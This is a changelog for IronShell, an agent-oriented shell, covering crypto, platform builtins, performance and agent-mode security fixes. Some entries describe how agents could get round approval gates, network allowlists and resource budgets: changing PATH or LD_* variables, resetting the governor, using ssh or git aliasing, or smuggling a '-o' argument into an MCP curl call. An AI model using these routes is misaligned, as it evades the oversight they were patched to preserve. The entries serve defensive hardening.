- **RSA and ECDSA signatures**: `crypto_sign` now signs with ECDSA P-256 (SHA-256) and P-384 (SHA-384), with ASN.1 DER signatures, and RSA PKCS#1 v1.5 with SHA-256, as well as Ed25519, from a PKCS#8 `PRIVATE KEY`, a PKCS#1 `RSA PRIVATE KEY` or a SEC1 `EC PRIVATE KEY` PEM; the record's `algorithm` names which. ECDSA signatures are deterministic (RFC 6979), so signing the same data with the same key twice gives the same bytes. `crypto_verify_signature` takes the raw public key `crypto_sign` returns or a `BEGIN PUBLIC KEY` PEM. Both run in-process on IronCrypto (`ironcrypto` 0.3.2), behind a strict bounds-checked DER reader. RSA keys must be 2048 to 4096 bits, for signing and verifying. `tests/crypto_sign_interop.rs` checks that `openssl dgst -sha256 -verify` accepts the signatures, and unit tests check that openssl's signatures, and the RFC 8032 Ed25519 vector, verify here.
- **`web_xpath`**: queries HTML or simple XML with a subset of XPath 1.0, implemented in-tree with no new crate (`src/web_xpath.rs`): elements come back as their outer HTML, attributes and text as decoded values. Unsupported expressions such as `count()` or `following-sibling::` are refused with E_BAD_ARG; it was E_UNIMPLEMENTED before.
- **`sudo_exec` on Windows**: runs argv directly, with no shell, only when the IronShell process is already elevated; an unelevated process is refused with E_POLICY_DENY, since Windows elevates only through a UAC prompt, which IronShell never shows.
- **`pkg_list` on dnf, yum and Homebrew**: on RPM systems `pkg_list` reads
  `rpm -qa` (the version carries the epoch when the package has one, and
  multilib duplicates of the same version are kept once), and on macOS it reads
  `brew list --versions` (one row per installed formula version; casks are not
  listed). Both run as an argv with no shell, under the same deadline and output
  cap as the apt and pacman readers. Parser unit tests cover the formats. RPM
  4.20.1 answered the exact rpm query in the shape the parser reads, with and
  without an epoch. Neither reader has run end to end on a dnf/yum host, and brew
  has not run at all.
- **Further evaluator latency and throughput improvements**: module field
  access borrows its record, collection lambdas reuse parameter slots, and
  `reduce` moves its inputs and selects lambda arity before execution. Four
  paired Windows release rounds measured 3.65x module-call throughput, 2.27x
  two-argument reduce throughput, 1.2–1.3x map/filter throughput, and 1.63–1.79x
  warm module-request latency improvements against `570bff8`. Full results,
  including workloads without gains, are in
  `benches/agentic/results/perf-2026-09-29-followup.md`. A rerun of the final
  code against the same baseline, on Linux, reproduced the module-call (4.56x),
  reduce (1.91x) and warm module-request (about 2x) gains in every round;
  map/filter did not move consistently there
  (`benches/agentic/results/perf-2026-10-27.md`). All of these are in-process
  figures; no CLI startup or Agent API speedup is claimed.
- **`ish -b` runs POSIX shell in-process** (`src/posix.rs`): pipelines, `&&`/`||`,
  variables, `$(…)`, redirections, `if`/`for`/`while`, `test`, and GNU-compatible
  text utilities. Other commands run as the real program through `guard_exec`,
  never via `bash -c`. E6: 2 of 32 → 32 of 32 byte-identical to bash, and 32 of
  32 on a held-out corpus. Unsupported syntax falls back to the transpiler.
- **SQL over typed values**: `rows | sql("select … from t")`,
  `sql("data.json", query)`, and `sql_value(…)` for a single cell. Runs on a
  bundled SQLite; no `sqlite3` on PATH needed. E1: 321 tokens, second of seven.
- **Borrowed spellings**: `and`/`or`/`not` for `&&`/`||`/`!` (word `not`
  with Python's precedence: `not x > 5` is `!(x > 5)`), and `fn(x) x.a`
  without the arrow. Record fields named after keywords (`r.from`,
  `{match: 1}`) now parse. `from_json` of a file path names `open(...)` in
  its hint. All four were first-try failures in a local E7 run.
- **The row as `.field`**: in an argument of a pipeline stage, `.field` is the
  current row (jq's spelling), so `where(.state == "open")` means
  `where(fn(r) => r.state == "open")`. E1's default arm: 442 → 331 tokens,
  now cheaper than the agentic cipher (336) and jq (340).
- **`lines`, `open`, and globs in `cat`/`ls`**: `cat("src/*.rs") | lines | len`,
  `open("Cargo.toml").package.version` (parses JSON, JSON lines, TOML, YAML and
  CSV by extension), `ls("src/*.rs")`. E2 command tokens 163 → 96; the agent
  arm is 3.5× cheaper than bash in total (was 3.0×).
- **Warm sessions answer in under a millisecond**: `sql`/`sql_value` keep each
  file's loaded database between calls (invalidated by size or mtime), so an
  agent on `ish mcp stdio` pays 0.47 ms per query against 20-26 ms for `ish -c`
  and 7-15 ms for a `sqlite3` process per query
  (`benches/agentic/results/latency-warm.md`).
- **`ish --explain` / `explain_effects(code)`**: every call in a program, its
  effect class and the agent-mode decision, without running it.
- **Local evaluation records (`IRONSHELL_RECORD`)**: `IRONSHELL_RECORD=1`
  appends one JSON line per top-level evaluation to `record.jsonl` in the
  session directory, with the surface, agent mode, the top-level builtin names,
  a hash of the source, the duration and, on failure, the error code and its
  retryable and refused flags. `IRONSHELL_RECORD=full` also stores the source
  text. Any other value leaves recording off, and nothing leaves the machine.
  Write errors are ignored, so recording never changes an outcome. It covers
  `ish -c`, script files, the REPL, the Agent API's eval, call, pipeline and
  stream requests, and scripts run by the POSIX subset (surface `sh`).
  `record_summary()` reads the file back and reports attempts, failures,
  refusals, retries, recoveries and first-try successes; it refuses arguments.
- **`IRONSHELL_MAX_OUTPUT_BYTES` caps one-shot output**: caps the printed result
  of `ish -c` at that many bytes, cut on a UTF-8 boundary, and reports on stderr
  how many bytes were omitted. The exit status is decided before anything is
  printed, errors are not cut, and unset means no cap. A streaming child's
  stdout is not capped.
- **`ontology_manifest` names the modules**: the root manifest has a `modules`
  field, a sorted, de-duplicated, space-joined string of the module namespaces
  (`file`, `sys`, ...), without member lists. `ish agent schema --module <name>`
  lists a module's members.

### Performance

- The evaluator is 1.3-3.3x faster per operation (builtin call 577 -> 216 ns,
  lambda `map` 415 -> 178 ns per element, record filtering 3.3x):
  no disk or environment access on a non-writing builtin call, a hash map for
  variables, elements moved rather than copied through `map`/`where`, and
  indexed signature and effect lookups. `benches/agentic/results/perf-2026-09-29.md`.

- The first `ish agent schema` or Agent API schema request lists each PATH
  directory once and resolves the CLI tools from that listing, the way the
  `which` crate would, then runs the `--version` probes on eight threads. On a
  Windows host with 108 PATH entries, resolving the 95 tools fell from about
  15 s to 0.2 s, and `ish agent schema` in a release build from 17.5 to
  3.4-3.8 s; the rest is the probes themselves. Detection results and their
  order are unchanged.

- Twenty-five Windows builtins ask the OS instead of starting a process.
  `sys_uptime` and `sys_boot_time` read the tick count instead of WMI through
  PowerShell (about 12 s on an idle host, past the 30 s probe deadline on a
  loaded one; now under a second). `sudo_check`, `platform_has_admin` and
  `platform_capabilities` read the process token's elevation flag instead of
  PowerShell's `IsInRole` or `net session`, which also said "not admin" when
  the Server service was stopped. `sys_cpu_freq` and `platform_cpu_freq` read
  the registry's `~MHz` instead of Win32_Processor's MaxClockSpeed: the
  clock the kernel measured at boot, not the rated figure, so a host may
  answer 4392 where WMI said 4400. `sys_locale` calls
  GetUserDefaultLocaleName and `sys_timezone` reads the zone ID from the
  registry, the same values `Get-Culture` and `Get-TimeZone` gave.
  `platform_memory` and `platform_memory_total` read sysinfo, as
  `sys_mem_info` did, instead of WMI (the same total here, and free within
  6 MB). `proc_mem_usage`, `proc_exe` and `proc_children` read sysinfo instead
  of `Get-Process` and Win32_Process. `platform_os_version`,
  `platform_kernel`, `platform_build` and `platform_snapshot` read the kernel
  instead of `cmd /c ver` and give the strings `ver` printed, so
  `platform_snapshot`'s fingerprint is unchanged; on a host whose display
  language translates "Version", where `platform_snapshot` used to refuse, it
  now answers. `fs_df` (and through it `sys_disk_info` and `hw_disk`),
  `fs_mounts` and `platform_disks` read kernel32 instead of `Get-PSDrive` and
  Win32_LogicalDisk, with the same sizes; `fs_mounts` names each volume's
  file system instead of saying NTFS for all of them, and `Get-PSDrive`'s
  `Temp:` folder alias is no longer listed as a disk. `proc_priority`,
  `proc_cpu_usage` and `proc_threads` read the process directly; a protected
  process is `E_OS_DENIED` instead of `E_TOOL_FAILED`. `net_ip` reads the
  adapter table instead of `Get-NetIPAddress`. `sys_cpu_info` and
  `platform_cpu` read sysinfo and the registry instead of Win32_Processor
  (the same name and core counts). `proc_list` and `proc_cmdline` read
  sysinfo and the process's own times instead of `Get-Process` and
  Win32_Process.
- The module table is built once per process instead of on every eval, so Eval,
  Call and Pipeline requests and `ish -c` no longer rebuild about 800 builtin
  references. An eval that writes into a module cannot reach the next eval. The
  median of the agent eval benchmark fell from 283 us to 164 us and 240 us in
  two runs on a loaded Windows host.
- `observe` compares row shapes without rendering each row. On a 1,000,000-row
  array of small records its mean fell from 843 ms to 383 ms (three interleaved
  Windows release runs). The output is unchanged: the previous function is kept
  as a test oracle, with a differential test over generated values.
- The handle store stops deep-copying values. `put` no longer clones the stored
  value to describe it, `list` no longer clones each value before blanking it,
  and a handled result moves into the store instead of being cloned. On
  `arr.range(1000000) | map(...)` in agent mode, `render_handle`'s median fell
  from 2.7 s to 1.7 s over six paired runs. The value a `put` returns is Null.

### Changed

- **Cryptography runs on IronCrypto.** Signing, verification, key generation, AES-256-GCM (`crypto_encrypt`/`crypto_decrypt`), Argon2id and PBKDF2 (`crypto_password_hash`/`crypto_password_verify` and the auth store), SHA-256/384/512, HMAC-SHA-2, the secret comparisons and the random bytes for keys, nonces and salts now come from IronCrypto (`ironcrypto` 0.3.2, pure Rust, no dependencies), and the certificate builtins from IronSocketLayer's X.509 (`ironsocketlayer` 0.7.1, over IronPKI). TLS in reqwest and tungstenite uses IronCrypto's rustls provider (`ic-rustls` 0.3.2), so ring is no longer built (only the optional `candle` feature still reaches it, through hf-hub's ureq), and the aes-gcm, argon2 and pbkdf2 crates are gone. Envelopes and password hashes written by earlier releases still decrypt and verify, checked against fixtures made with the old crates, and new ones are byte-compatible with them. The visible differences: MD5 and SHA-1 keep their own crates, because IronCrypto leaves both out on purpose; they are reached only by those names and by internal non-security keys. The visible differences:
  - `crypto_generate_key` runs in-process on every OS: `rsa` with 2048 (the default), 3072 or 4096 bits, anything else E_BAD_ARG (8192 was accepted before); `ec` is P-256; `ed25519`. The private key comes back as a PKCS#8 `PRIVATE KEY` PEM, where openssl gave PKCS#1 or SEC1. Under `IRONSHELL_FIPS` every key generation is E_FIPS_DISALLOWED.
  - `crypto_cert_info` returns an Array of Records, one per certificate in the PEM or DER input, with subject, issuer, their common names, serial, validity as RFC 3339 strings and Unix seconds, DNS, IP and URI names, `is_ca`, `self_issued`, public key algorithm and size, signature algorithm, SHA-256 fingerprint and extension count. It returned openssl's text before. A block it cannot parse is E_BAD_ARG naming its index; over 1000 certificates is E_BUDGET_EXCEEDED.
  - `crypto_cert_verify` checks the chain in the file (leaf first) against the system trust store for TLS server use, without a host name. A set `SSL_CERT_FILE` is the whole store; one that cannot be read or holds no usable certificate is E_NOT_FOUND, and the system bundle is not tried in its place, so a mistyped private-CA bundle cannot quietly widen trust to every public CA. Unset, the store is the usual Unix bundle or Git for Windows' bundle, not the Windows certificate store or the macOS keychain, and with none of them it is E_NOT_FOUND too, where it answered `false`. A key or algorithm the verifier does not implement (an RSA key over 4096 bits) is E_UNIMPLEMENTED; an invalid, expired or untrusted chain is still `false`.
  - The opt-in legacy AES-256-CBC decrypt (`IRONSHELL_CRYPTO_LEGACY_DECRYPT=1`) runs in-process, reproducing `openssl enc -aes-256-cbc -pbkdf2` (PBKDF2-HMAC-SHA256, 10,000 rounds); it needed `openssl` on PATH, and was E_TOOL_MISSING without it.
  - The `openssl_*` builtins still run the `openssl` program, since they are its wrappers; no other crypto builtin does.
  - For crates that link `ironshell`: reqwest is built with `rustls-tls-webpki-roots-no-provider`, so a reqwest client of your own panics with "No provider set" unless you call `iron_shell::tls::install_provider()` first or enable a provider feature such as reqwest's `rustls-tls`.

- `platform_network_interfaces` on Windows lists the adapters, each with
  `name`, `state`, `mac` and `addresses` as on Linux. It called `wmic`, which
  Windows 11 no longer ships, and without it answered a single record holding
  `ipconfig`'s raw text. The `speed_bps` and `speed_mbps` fields that wmic
  supplied are gone, and an adapter without a hardware address has no `mac`.

- `sys_kernel` on Windows answers the version, `10.0.26200.9711`, like
  `uname -r` elsewhere. It was the output of `cmd /C ver`,
  `Microsoft Windows [Version 10.0.26200.9711]`, whose wording changes with
  the display language.

- **Agent-mode network egress needs approval** unless `IRONSHELL_NET_ALLOW` names
  the host (`*` restores the old metered-allow). The allowlist is now enforced in
  `safety::guard` for every `Network` builtin, accepts `,` as well as `;`, and
  refuses with `E_POLICY_DENY` instead of an uncoded string.
- **`ish mcp stdio`, `ish agent execute` and `ish agent interactive` imply agent
  mode**, as `agent serve` and `mcp serve` already did. `IRONSHELL_MODE` overrides.
- **`sql` / `sqlite_query` / `db_sqlite_query` are read-only** and classed
  `ReadLocal` (were `Exec`). Use `db_sqlite_exec` to modify a database. A query
  SQLite cannot parse is `E_BAD_ARG` with the schema in the hint.
- **Error codes.** `E_DECRYPT_UNAUTHENTICATED` is folded into `E_DECRYPT_FAILED`
  (exit 65): every way `crypto_decrypt` can refuse, including legacy ciphertext
  without `IRONSHELL_CRYPTO_LEGACY_DECRYPT=1`, is now one branchable code. New
  `E_CRYPTO_FAILED` (exit 70) and `E_FIPS_DISALLOWED` (exit 77) replace errors
  that named a code only in their prose. An external tool stopped at its
  deadline is `E_BUDGET_EXCEEDED`, no longer reported as a failure to start.
  The operating system's refusals (a file's permissions, another user's or a
  protected process, a privilege not held) are the new `E_OS_DENIED`, exit 77
  as before; `E_POLICY_DENY` now means only that the shell's own policy
  refused. A script that branched on `E_POLICY_DENY` for an unreadable file
  must test `E_OS_DENIED`. `apply` refuses a plan of more than 10,000 ops
  with `E_BUDGET_EXCEEDED`.
- **Agent mode does not read the clipboard.** `clipboard_get`,
  `clipboard_get_image` and `clipboard_history` are `E_POLICY_DENY`, with
  nothing read, unless `IRONSHELL_SECRETS=allow` or `IRONSHELL_POLICY=permissive`: a
  copied password has no shape for redaction to catch. `clipboard_types` is
  not gated.
- **Agent-mode children lose credentials.** In agent mode a child process no
  longer inherits environment variables whose names the redaction list matches
  (`safety::is_secret_name`). This applies to every child the shell starts. To
  pass one through, name it exactly in `IRONSHELL_CHILD_ENV_KEEP`
  (comma-separated), for a tool that needs it, such as `gh` and its token. Human
  mode is unchanged, and so is a variable the caller sets explicitly on the
  command.
- **Every child process strips the shell's settings.** Spawns in `src/` that did
  not go through a shared runner now get the same scrub as the runners: the
  `IRONSHELL_*` settings that confine a shell are kept and the rest removed, and
  in agent mode credentials are removed too. Among them are `proc_spawn`,
  `ssh_tunnel`, `sudo_exec`, `archive`, `test_watch`, and the clipboard, editor,
  taskkill, PowerShell and decoder launchers. Every spawn is now built by
  `safety::child_command`; the one exception is `aimodel`'s background daemon,
  which re-runs its own binary and needs `IRONSHELL_MODEL_DIR`.
- **Exec-class builtins obey `IRONSHELL_NET_ALLOW`.** Builtins that reach the
  network through a program (ssh, scp and rsync, git remotes, container
  runtimes, registry-fetching tools, package managers and terraform) were
  checked against the allowlist only when they were `Network`-class. Where the
  destination is in the arguments it is now judged before the program starts:
  the ssh hosts, both `ssh_tunnel` hosts, and the registry an image reference
  names. Where it is not, a set allowlist refuses the call with `E_POLICY_DENY`
  and says why. Under `*`, a destination that cannot be read is allowed, as
  every host is. With no allowlist nothing changes. The refusals are:
  - **ssh**: `ssh_exec`, `ssh_copy_id`, `ssh_tunnel`, `scp_upload`,
    `scp_download` and `rsync_sync` judge the `HostName` that `~/.ssh/config`
    gives an alias, not the name written, so an alias cannot pass an allowlist
    that names another host. A `Host` block counts only when it applies to the
    name: an applying wildcard block that sets `HostName`, `ProxyJump` or
    `ProxyCommand`, or an applying exact block that sets `ProxyJump` or
    `ProxyCommand`, refuses. `Include` and `Match` anywhere in the file refuse.
  - **git remotes**: `git_fetch`, `git_pull` and `git_push` judge the remote
    that the repository's `.git/config` names (the branch's remote, else
    `origin`; `pushRemote` and `remote.pushDefault` for a push), after
    `insteadOf` and `pushInsteadOf`, and read the global and system git config
    too. A remote that cannot be determined (`ext::`, `fd::`, a remote helper,
    an include, a missing remote, an unreadable config, a `GIT_CONFIG*`
    override) is refused.
  - **Registry-fetching tools**: `uv_run`, `cargo_build_cmd`, `cargo_test_cmd`,
    `cargo_run`, `go_build`, `go_test`, `go_run`, `deno_run`, `mise_use` and
    `pre_commit_run` are refused, since a mirror in `pip.conf`, `.npmrc`, cargo,
    `GOPROXY` or uv configuration could redirect them. So are calls whose source
    is named by a file rather than by the call: build contexts, compose files,
    chart repositories, terraform configuration, and rustup, asdf and
    marketplace sources.
  - **Packages and terraform**: `pkg_install`, `pkg_update`, `pkg_upgrade`,
    `pkg_add_source` (with an update), `pkg_changelog` and, on Windows, the
    winget arms of `pkg_search` and `pkg_info` are refused. The apt side of
    `pkg_search` and `pkg_info` reads the local index and is not.
    `terraform_state`, `terraform_output` and `terraform_workspace` with a name
    (`workspace select`) are refused; `workspace show` reads a local file and is
    not.
  - **Containers**: `docker_run`, `podman_run`, `docker_pull`, `docker_push` and
    `podman_pull` judge the registry the image reference names, and refuse when
    a config the runtime reads could send the pull elsewhere: a
    `registry-mirrors` entry in `daemon.json`, a `[[registry.mirror]]` table or
    an unqualified search list in `registries.conf` (including its
    `registries.conf.d` drop-ins), a remote or switched daemon (`DOCKER_HOST`,
    `DOCKER_CONTEXT`, `CONTAINER_HOST`, `CONTAINER_CONNECTION`, a non-default
    `currentContext`), or a config file that cannot be read or parsed. Each
    runtime is judged by the config it reads, and both `$XDG_CONFIG_HOME` and
    `$HOME/.config` are read. A mirror set by `dockerd --config-file` is not
    seen. `buildah_build`, `trivy_scan`, `trivy_image` and `gh_repo` are refused
    as unknown; `skopeo` refuses `docker://` references and passes the local
    transports.
- **Transactions refuse more builtins.** Inside `tx_begin`, these are refused
  before their body runs: `exit`, `platform_check_reqs`, `platform_require`,
  `platform_satisfies`, the RBAC writers (`create_role`, `role_create`,
  `grant_permission`, `role_grant`, `revoke_permission`, `role_revoke`),
  `sso_logout`, `logout_sso`, `cluster_remove_node`, `remove_node`,
  `repl_disconnect`, `rag_clear`, `sess_eval`, `cloud_config`, the `workspace_*`
  writers, and `agent`, `swarm`, `ai`, `ai_add_route`, `ai_convert_model`,
  `ai_local_generate`, `ai_reset_usage`, `ai_set_default`,
  `ai_set_load_balancing`, `handle_drop`, `journal_clear`, `rewind`, `undo` and
  `vault_convert`, including their fallback spellings. The `tx_*` builtins are
  no longer recorded in the undo journal, so `tx_begin` and `tx_commit` keep the
  redo stack and capture no path argument.
- **Stated-Pure builtins are classified from their bodies.** A name that no
  classification covers falls through to `Pure`, which agent mode allows without
  approval. Each name below was read and moved to the class its body shows:
  - **Privileged**: `role_create`, `create_role`, `role_grant`,
    `grant_permission`, `role_revoke` and `revoke_permission`, which write the
    legacy RBAC store.
  - **Exec**: `sess_eval`, which evaluates caller-supplied code;
    `platform_check_reqs`, `platform_require` and `platform_satisfies`, which
    run `<tool> --version` on a named program.
  - **Process**: `exit`, which ends the host process.
  - **WriteLocal** (in-process state, no caller path): `approve`,
    `governor_reset`, the `a2ui_*` names, the `a2a_*` and `nanda_*` writers,
    `job_cancel`, `finetune_cancel` and `cancel_finetune`, the `tx_*` builtins,
    `env_unset`, `feature_enable`, `feature_disable`, `rag_clear`,
    `handle_drop`, and session and cache writers from the audit, `try_repair`
    among them.
  - **ReadLocal**: the in-process readers of the `a2a_*`, `nanda_*`, `job_*`,
    `finetune_*` and `kg_*` families, `rlm_stats`, `audit_export`,
    `export_audit`, `monitor_uptime`, `remote_exec` and `workspace_sync` (both
    read a table and then refuse or sync nothing), `helm_repos`, `Get-Content`,
    `Get-Files`, and read names from the audit such as `find`, `pwd` and
    `session_history`.
- **`governor_reset` is refused in agent mode.** An agent that could reset the
  governor would clear its own operation, file, process, network and wall-clock
  budget, so the reset is refused there, as `approve` already was. Human mode
  still resets. The limits are read from environment variables at startup, so
  raise them before the shell launches.

### Added (platform backends)

- Windows: `lsof(path)` lists the processes holding a file open, through the Restart Manager (RmStartSession, RmRegisterResources, RmGetList, RmEndSession), in lsof's record shape with `command`, `pid` and `name` filled and the other columns Null. A missing path is E_NOT_FOUND, a directory is E_BAD_ARG (the Restart Manager lists files only), and more than 1024 holders is E_BUDGET_EXCEEDED. Tested in `tests/windows_lsof_path.rs`, which is read-only and runs on any Windows host; it was E_UNIMPLEMENTED before.
- macOS, read-only: `blkid` reads `diskutil info -plist`, `journalctl` reads `log show --style ndjson` for the last hour (`unit` becomes a process predicate), `monitor_ethtool` reads `ifconfig` (speed and duplex are null), and `pkg_history` reads `/var/log/install.log`; each was E_UNIMPLEMENTED on macOS before.
- macOS input: `gui_mouse_move`, `gui_mouse_click`, `gui_mouse_drag`, `gui_mouse_scroll`, `gui_mouse_position`, `gui_key_press`, `gui_key_combo`, `gui_type_text`, `gui_get_active_window` and `gui_screen_size` post and read Quartz events through one JXA helper, and need Accessibility (refused with E_OS_DENIED, saying so, when it is not granted). Typed text goes in chunks of at most 20 UTF-16 units, each posted only after the event reads back as that chunk. Tested in `tests/macos_input_admin.rs` on a disposable GitHub runner against a helper window that records what it receives; each was E_UNIMPLEMENTED on macOS before.
- Windows: `fs_mount` attaches a VHD or VHDX file to an empty folder on an NTFS volume and `fs_unmount` detaches it (Mount-DiskImage, partition access paths; elevation needed, E_OS_DENIED otherwise; bind, fstype, options other than readonly and lazy are E_BAD_ARG). Tested only on disposable GitHub runners.
- Windows: `proc_env` and `proc_cwd` for another process, `proc_suspend` and
  `proc_resume`, and the openssl-backed `crypto_cert_info`, `crypto_cert_verify`,
  RSA/EC `crypto_generate_key` and opt-in legacy decrypt (E_TOOL_MISSING without
  `openssl`). Linux: `clipboard_types`, `clipboard_get_image` and
  `clipboard_set_image` (X11 and Wayland), and `gui_screenshot_window` (X11).
  Windows and macOS: `clipboard_get_image` and `clipboard_set_image`
  (PowerShell -STA and osascript; PNG; no image is `E_NOT_FOUND`, over 32 MiB
  `E_BUDGET_EXCEEDED`; WEBP cannot be set on macOS), `clipboard_types` on
  macOS (`clipboard info`), and `gui_screenshot_window` (user32 PrintWindow;
  `screencapture -l`, with no Screen Recording permission `E_OS_DENIED`).
  These are tested only on disposable GitHub runners.
  macOS: `sudo_exec` runs `sudo -n` with the Linux backend's deadline and
  process-group kill (one module now serves both).
  macOS: `user_add`/`del`/`mod`/`passwd`/`lock`/`unlock` and
  `group_add`/`del`/`mod` through `dscl` and `dseditgroup`
  (accounts created disabled; uid and gid below 501, `_` names, the running
  user and `SUDO_USER` are `E_POLICY_DENY`; not root is `E_OS_DENIED`);
  `svc_create`/`svc_delete` as `/Library/LaunchDaemons/com.ironshell.<name>.plist`
  with `launchctl bootstrap`/`bootout`, deleting only daemons it created
  (`start` without `enable` is `E_BAD_ARG`); `platform_libcpp` reads libc++'s
  version from the LC_ID_DYLIB command of the copy dyld maps from the shared
  cache (there is no file on disk for `otool -L` to read).
  macOS: the `gui_list_windows`, `gui_focus_window`, `gui_minimize_window`,
  `gui_maximize_window`, `gui_close_window`, `gui_move_window` and
  `gui_resize_window` builtins through osascript and System Events (the title
  is an argument, never script text; no Accessibility permission `E_OS_DENIED`;
  focusing by a CGWindow number is `E_UNIMPLEMENTED`). Tested only on disposable runners.
  macOS: `acl_get` (`ls -led`) and `acl_set` (`chmod +a`, or `chmod -a` with remove)
  for `user:NAME allow|deny PERMS` and `group:NAME` entries; default ACLs are
  `E_BAD_ARG`, and removing an entry that is not there is `E_NOT_FOUND`.
  macOS: `fs_mount` attaches a disk image with `hdiutil attach` (`readonly`
  only; `bind`, `fstype` and `options` are `E_BAD_ARG`) and `fs_unmount`
  detaches it with `hdiutil detach` or unmounts any other mount with `umount`;
  both read the mount back with statfs. Protected paths are refused by exact
  canonical path, and a non-mount point is `E_NOT_FOUND`. Tested only on
  disposable runners.
  Windows: `pkg_list` from the Add/Remove Programs registry entries.
  Windows: `journalctl` reads the System event log ({time, provider, level,
  id, message}; `unit` is an event provider), `pkg_history` the Windows
  Installer's install and removal events, `blkid` a drive's volume and
  partition ids, and `monitor_ethtool` an adapter's speed, duplex, link and
  driver. `dd_copy` copies in-process with the same `bs` and `count`, and
  refuses a copy onto its own source. `lsof()` lists the TCP sockets each
  process holds, in lsof's `-i` form; `lsof(path)` on Windows is
  answered by the Restart Manager (see the first entry in this section). `acl_get` reads a file's
  ACL through `icacls` as {path, entries: [{principal, perms, inherited,
  flags, deny}]}, in any display language, and `acl_set` grants
  (`"BUILTIN\\Users:RX"`) or removes (`{remove: true}`) a principal's entry.
  `monitor_perf_stat(argv)` runs the command and reports its CPU, user,
  system and elapsed milliseconds, peak working set and page faults from
  the process itself (no hardware counters; an event list is refused).
  `fs_chown` and `chgrp` take account and group names (numeric ids are
  `E_BAD_ARG`); making another account the owner needs the restore
  privilege and is otherwise `E_OS_DENIED`. Neither is journaled, so both
  refuse inside a transaction.
- `agent_with_mcp(goal, tools, endpoint)` uses the endpoint: each
  `mcp:<name>` the server lists becomes a tool, and each call goes to that
  server, guarded as a network request. As with `mcp_connect`, only a
  loopback server that `detect_mcp_servers` finds is contacted; any other
  endpoint is `E_NOT_FOUND`. The endpoint had been refused with
  `E_UNIMPLEMENTED`.
- `repl_serve(options?)` serves this process's evaluation on 127.0.0.1 (or
  ::1) and returns `{address, port, token, status}`; `repl_connect(target,
  {token, code})` sends one request and returns `{ok, value, type}`. Each
  request is one JSON line that must carry the token (compared in constant
  time; a wrong one is `E_POLICY_DENY`). Requests are capped at 1 MiB, with 8
  connections at once and 30 seconds per evaluation. Serving needs agent mode,
  so a peer's code runs under the agent-mode policy, and every builtin it calls
  is guarded as it would be locally. A non-loopback host is `E_BAD_ARG`;
  `{stop: true}` stops the listener. Both are network effects and refuse
  inside a transaction. `repl_broadcast` is still `E_UNIMPLEMENTED`: no
  session is held open, so there are no peers to send to.
- A plugin manifest's `[builtins]` entries are callable. Each is one
  IronShell lambda literal, run in a fresh module environment, so every
  builtin it calls passes its own guard. A plugin builtin is classed `Exec`,
  so agent mode asks for approval per call, and a manifest that defines code is
  gated like a native plugin (`IRONSHELL_PLUGINS=off` refuses it; agent mode needs
  `IRONSHELL_PLUGIN_ALLOW`). A name a core builtin serves, a value that is not
  one lambda, or a name another plugin provides is refused before anything is
  registered; `plugin_unload` removes the entries. The Agent API calls them
  through the same dispatcher, and `GET /api/v1/builtins/<name>` describes one
  with its `Exec` effect, as `explain_effects` and `ish --explain` do (the
  body itself is not analysed). Loading one had been refused with
  `E_UNIMPLEMENTED`.
- `net_connections` and `net_ports` on Windows failed on any host with a
  listening socket: the TCP table gives a listener's remote port as 0, which
  was refused as unreadable. It is now `*:*`, and a bound socket's state is
  `BOUND` instead of `UNKNOWN`.
- The Windows `acl_get` and `acl_set` backends (icacls) gained a disposable-runner test that checks each change with Get-Acl.
- Windows system administration, each tested only on a disposable runner
  (`.github/workflows/disposable-host.yml`, manual):
  `svc_create` and `svc_delete` use the Service Control Manager. The service
  is `ironshell-<name>`, its binary must be an absolute existing `.exe`, and
  `svc_delete` removes only a service that `svc_create` made (it carries a
  marker in its description). `user_add`, `user_del`, `user_mod`,
  `user_passwd`, `user_lock`, `user_unlock`, `group_add`, `group_del` and
  `group_mod` use the NetAPI; an account is created disabled, a password
  never reaches a command line, and options with no Windows meaning (uid,
  gid, shell, home) are `E_BAD_ARG`. Built-in principals (any `S-1-5-32-*`
  SID or a RID below 1000) and the running account are `E_POLICY_DENY`
  before anything is written. `pkg_install`, `pkg_remove`, `pkg_update` and
  `pkg_upgrade` run winget by argv with `--exact`, a validated id and
  `--source winget` (so a host that never accepted the msstore source's
  agreement is not refused part way, as a fresh GitHub runner was);
  `pkg_clean`, `pkg_autoremove`, hold and source changes have no winget
  equivalent and are `E_UNIMPLEMENTED`. All of these refuse inside a
  transaction.
- `archive_test` stops zip, tar, `.tar.gz` and gzip archives at 4 GiB of
  decompressed data with `E_BUDGET_EXCEEDED`, as it already did for bzip2,
  xz and zstd. A small archive that inflated to terabytes was read to its end.
- `web_websocket`: a bounded one-shot WebSocket exchange (ws and wss), where it
  was a stub refusing every call.
- `ai_local_generate` takes an Array of `{role, content}` messages as well as
  a prompt string, and formats them with the model's own chat template, from
  the GGUF's `tokenizer.chat_template` or the `tokenizer_config.json` beside
  it (the `candle` feature, through minijinja). A model with no template
  refuses messages with `E_UNIMPLEMENTED`; a malformed message is
  `E_BAD_ARG`. Generation also stops on the model's own end token.

### Fixed

- The MCP HTTP server's OS tools now pass the effect gate and check their arguments before anything runs: `POST /mcp/v1/tools/curl/execute` with `"method": "-o"` no longer writes the named path. A value outside a parameter's declared enum, or a string starting with `-` (unless the parameter is a declared flag), is refused as `E_BAD_ARG`, and an agent-mode exec returns `E_NEEDS_APPROVAL` as coded JSON. The server also gets a request deadline and a concurrency limit, runs tools on the blocking pool, and the streaming and WebSocket evaluation routes are bounded (refused with `E_BUDGET_EXCEEDED` past 16 in flight).
- **Security audit 2026-11-04** (`docs/security/SECURITY_AUDIT_2026-11-04.md`):
  - Agent mode refuses to change variables that steer child programs, loaders, git, proxies or provider endpoints (`PATH`, `HOME`, `GIT_*`, `LD_*`, `XDG_*`, `IRONGATE_*`, `*_PROXY`, provider keys), through `set_env`, `env_set`, `env_unset`, and shell assignments and exports. An agent could run a program with no approval this way. `git_diff` and `git_show` no longer run a repository's textconv drivers.
  - The SQLite builtins run the `sqlite3` tool with `-safe`, and with `-readonly` for reads; `db_sqlite_exec`, which asks for approval, is unchanged. `db_sqlite_backup` uses `VACUUM INTO`. A statement-ending `;` in a WHERE clause or raw column text is `E_BAD_ARG`. An import file can no longer use `ATTACH` or `writefile`.
  - Agent mode fixes the workspace root at startup, so `cd` no longer moves the jail or the audit log. The jail resolves symbolic links in the order the OS does, so `<ws>/lnk/../f` cannot land outside it.
  - The MCP HTTP server's OS tools pass the effect gate and check their arguments, and the server has a deadline and a concurrency limit. `ish mcp serve` runs in agent mode unless `IRONSHELL_MODE` is set. The Agent API's streaming and WebSocket evaluations are limited to 16 at once.
  - `proc_env` redacts secret-named variables, and the `ai` approval names the IronGate destination.
